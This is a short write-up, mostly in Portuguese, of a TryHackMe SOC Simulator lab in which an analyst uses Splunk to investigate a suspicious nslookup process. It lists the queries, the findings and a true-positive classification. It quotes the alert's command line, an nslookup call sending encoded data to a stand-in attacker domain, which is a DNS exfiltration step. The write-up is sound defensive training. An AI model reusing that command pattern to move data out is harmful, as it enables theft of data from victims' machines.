# SOC Simulator - Suspicious Process Investigation

## Overview

Investigação de um alerta de processo suspeito utilizando Splunk em um ambiente simulado no TryHackMe.

## Alert Details

**Host:**  
win-3450

**Process Name:**  
nslookup.exe

**Process PID:**  
3952

**Parent Process:**  
powershell.exe

**Parent PID:**  
3728

**Command Line:**  
"C:\Windows\system32\nslookup.exe" 8AAAAbAAAAQ2xpZW50UG9ydGZvbGlv.haz4rdw4re.io

**Working Directory:**  
C:\Users\michael.ascot\downloads\exfiltration\

## Investigation

**Tool:**  
Splunk

**Queries:**

```spl
index=* process.pid=3952
```

Objetivo: Localizar o evento relacionado ao processo.

```spl
index=* "haz4rdw4re.io"
```

Objetivo: Identificar outros eventos relacionados ao domínio suspeito.

```spl
index=* host.name="win-3450"
```

Objetivo: Verificar atividades relacionadas a máquina afetada.

## Recommended Actions

- Isolar a máquina caso esteja infectada.
- Bloquear o domínio suspeito.
- Investigar o comando PowerShell.
- Verificar possíveis tentativas de exfiltração de dados.


## Findings

- Processo nslookup.exe executado através do PowerShell.
- Comunicação com domínio suspeito.
- Execução realizada em diretório relacionado a exfiltração.
- Possível tentativa de DNS Exfiltration.

## Classification

True Positive

## Escalation

Escalar o alerta para investigação da máquina e possível comprometimento.
